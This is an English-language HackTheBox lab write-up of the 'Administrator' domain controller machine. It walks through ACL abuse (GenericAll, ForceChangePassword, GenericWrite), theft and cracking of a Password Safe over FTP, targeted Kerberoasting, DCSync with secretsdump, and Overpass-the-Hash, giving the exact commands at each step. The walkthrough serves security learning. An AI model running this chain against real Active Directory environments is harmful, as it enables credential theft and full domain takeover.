---
maquina: Administrator
plataforma: HackTheBox
so: Windows
dificultad: Medium
area: Active Directory
fecha: 2026-12-29
tags: [Active Directory, ACL, Kerberoasting, DCSync, Password Cracking]
cadena: [Assumed breach, GenericAll, ForceChangePassword, FTP / Password Safe (.psafe3), Targeted Kerberoasting (WriteSPN), DCSync]
resumen: "Administrator (HackTheBox) writeup: an Active Directory DC. A chained ACL abuse (GenericAll, ForceChangePassword, GenericWrite), a Password Safe stolen over FTP, targeted Kerberoasting and DCSync to Domain Admin."
---

Administrator is a medium Windows machine: a **domain controller (DC)** that is traversed almost entirely by **chaining ACL abuses** over Active Directory (**GenericAll**, **GenericWrite** and **ForceChangePassword**).

We obtain a user that belongs to the **Share Moderators** group, which we infer can access the **FTP** service, where we manage to steal a **Password Safe**.

From that **Password Safe** we extract the hash for offline cracking and, once its password is recovered, we open it and get several credentials. One of them is valid and has **GenericWrite** over another user, so we run a **targeted Kerberoasting** attack, gaining access to a new user that has rights to perform **DCSync** over the domain.

---

## 1. Recon and initial enumeration

On **Administrator** we start from an assumed-breach scenario with credentials for the user **Olivia**. The first step is a port scan of the host to map the attack surface.

```bash
nmap -Pn -n -p- --min-rate 5000 10.129.5.198
```
![nmap port scan results](../images/administrator1.png)

The open ports are 21, 53, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 5985 and 9389. With the open ports in hand, a detailed scan of each one is run to gather more information about the target.

```bash
nmap -Pn -n -p21,53,88,135,139,389,445,464,593,636,3268,3269,5985,9389 --min-rate 5000 -sSCV 10.129.5.198
```

![nmap detailed service scan results](../images/administrator2.png)

A few conclusions can be drawn from the results:

- The target is a DC in the *administrator.htb* domain. This is inferred from the open ports: 88 for Kerberos, 53 for DNS (also common on DCs), 389/636 for LDAP and 445 for SMB. All of these are typical of a domain controller.

The provided credentials are checked with:

```bash
nxc smb 10.129.5.198 -u olivia -p '<password>'
```

![nxc command output](../images/administrator3.png)

This confirms our hypothesis: we are indeed facing a DC in the *administrator.htb* domain.

We first try to access the **FTP** service, both as an anonymous user and as **Olivia**, without success in either case.

So we move on to ingesting **BloodHound** to enumerate **Active Directory**.


## 2. Initial access (ACL chain → FTP → Password Safe)

Once BloodHound is ingested, we look at the user **Olivia** to see whether it has any weak or misconfigured permission over another user/group/object that we can pivot through.

### 2.1 Chained ACL abuse (Olivia → michael → benjamin)

Starting from **Olivia**, we find a chain of misconfigured permissions to pivot between users.

- **GenericAll** over **Michael**: this permission allows changing Michael's password.

![GenericAll over michael in BloodHound](../images/administrator4.png)

Using the RPC service, we change the password:

```bash
net rpc password michael 'newpassword1234!' -U administrator.htb/olivia -S 10.129.5.198
```

![Changing the password via RPC](../images/administrator5.png)

We confirm the change:

```bash
nxc smb 10.129.5.198 -u michael -p 'newpassword1234!'
```

![Successful authentication with the new credentials](../images/administrator8.png)

- **ForceChangePassword** over **Benjamin**: the **Michael** account obtained above has **ForceChangePassword**, which lets us change Benjamin's password.

![ForceChangePassword over benjamin in BloodHound](../images/administrator7.png)

Using the same command, we change the password again:

```bash
net rpc password benjamin 'newpassword1234!' -U administrator.htb/michael -S 10.129.5.198
```

![Changing the password via RPC](../images/administrator9.png)

We confirm the change:

```bash
nxc smb 10.129.5.198 -u benjamin -p 'newpassword1234!'
```
![Successful authentication with the new credentials](../images/administrator6.png)

### 2.2 FTP and the backup.psafe3

The user **Benjamin** belongs to the **Share Moderators** group, which suggests it may be used to moderate shared folders. So we look at both SMB shares and FTP to see what it can reach.

SMB shares yield nothing interesting.

```bash
nxc smb 10.129.5.198 -u benjamin -p 'newpassword1234!' --shares
```

![Unsuccessful SMB share enumeration](../images/administrator10.png)

On FTP, authenticating as each of the users discovered so far had failed. However, **Benjamin** gains successful access to the FTP service, and listing its contents reveals a password manager called **Backup.psafe3**.

```bash
ftp ftp://benjamin:'newpassword1234!'@10.129.5.198
```

![Successful access and exfiltration of the .psafe3 file](../images/administrator11.png)

We exfiltrate it to the attacking machine and, after trying to open it with `pwsafe`, we see it needs a password to read its contents. So we extract the password hash with the *pwsafe2john* tool and crack it offline successfully.

```bash
pwsafe2john Backup.psafe3 > backup.hash
```

![Extracting the hash with pwsafe2john](../images/administrator12.png)

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt backup.hash
```
![Cracking the hash with JohnTheRipper](../images/administrator13.png)

Opening the password manager, we find a backup with three users' credentials: **alexander**, **emily** and **emma**.

![Password manager contents](../images/administrator14.png)

We test all the credentials to check their validity, and only the **emily** account turns out to be valid.

![Unsuccessful authentication for alexander](../images/administrator15.png)

![Successful authentication for emily](../images/administrator16.png)

![Unsuccessful authentication for emma](../images/administrator17.png)

## 3. Privilege escalation

### 3.1 Targeted Kerberoasting (emily → ethan)

Enumerating **Emily** in BloodHound reveals a **GenericWrite** permission over the user **Ethan**. This lets us edit the *SPN* attribute and run a **targeted Kerberoasting** attack to obtain its hash.

```bash
python3 targetedKerberoast.py --request-user ethan -o ethan.hash --dc-host dc.administrator.htb -k --no-pass -d administrator.htb -u emily
```

![Targeted Kerberoasting against ethan](../images/administrator18.png)

Once we have its hash, we crack it with JohnTheRipper.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt ethan.hash
```

![Hash cracked successfully](../images/administrator19.png)

We then enumerate **Ethan**'s permissions in BloodHound.

### 3.2 DCSync (ethan → domain)

Enumerating **Ethan**'s permissions in BloodHound shows it has **DCSync** over the **administrator.htb** domain. So we run a domain replication attack to dump the **NTDS.dit**, fully compromising the domain.

```bash
impacket-secretsdump administrator.htb/ethan:'<password>'@10.129.5.198
```

![Successful NTDS.dit dump via a domain replication attack](../images/administrator20.png)

With the domain Administrator's hash we request a TGT for it (Overpass-the-Hash).

```bash
impacket-getTGT -hashes aad3b435b51404eeaad3b435b51404ee:<hash> -dc-ip 10.129.5.198 administrator
```

![Obtaining a TGT for Administrator](../images/administrator21.png)

We access over WinRM and grab the flags:

![Accessing over WinRM with the previously obtained TGT](../images/administrator22.png)

![Flags obtained successfully](../images/administrator23.png)

## What I learned

Administrator is an almost pure walk through chained **ACL abuses**, with the twist that the link which unlocks everything sits in a service (FTP) that looked dead at first. My takeaways:

- **An ACL chain is followed, not guessed**: BloodHound maps `GenericAll` → `ForceChangePassword` → `GenericWrite`, and each ACE leads to the next. Any low-privileged user can pivot all the way to the domain just by chaining misconfigured permissions.
- **Don't write off a "dead" service**: FTP let no one in until **benjamin**, through its **Share Moderators** membership, finally had access. The clue was the odd group; it pays to revisit parked services every time you gain a new identity.
- **A Password Safe is loot**: `pwsafe2john` + John recover the master key of the `.psafe3`, and inside were reusable credentials.
- **GenericWrite = targeted Kerberoasting**: with write access to **ethan**'s SPN we force an SPN, request the TGS and crack it offline, without touching its password. ↳ deep dive: [Targeted Kerberoasting (WriteSPN)](/en/blog/targeted-kerberoasting-writespn/).
- **DCSync closes the box**: ethan had replication rights → dump `ntds.dit` and, with the Administrator hash, Overpass-the-Hash to the domain.

A candidate for its own concept post: the **ACL abuse chain** (GenericAll / ForceChangePassword / GenericWrite), which doesn't have a blog post yet.
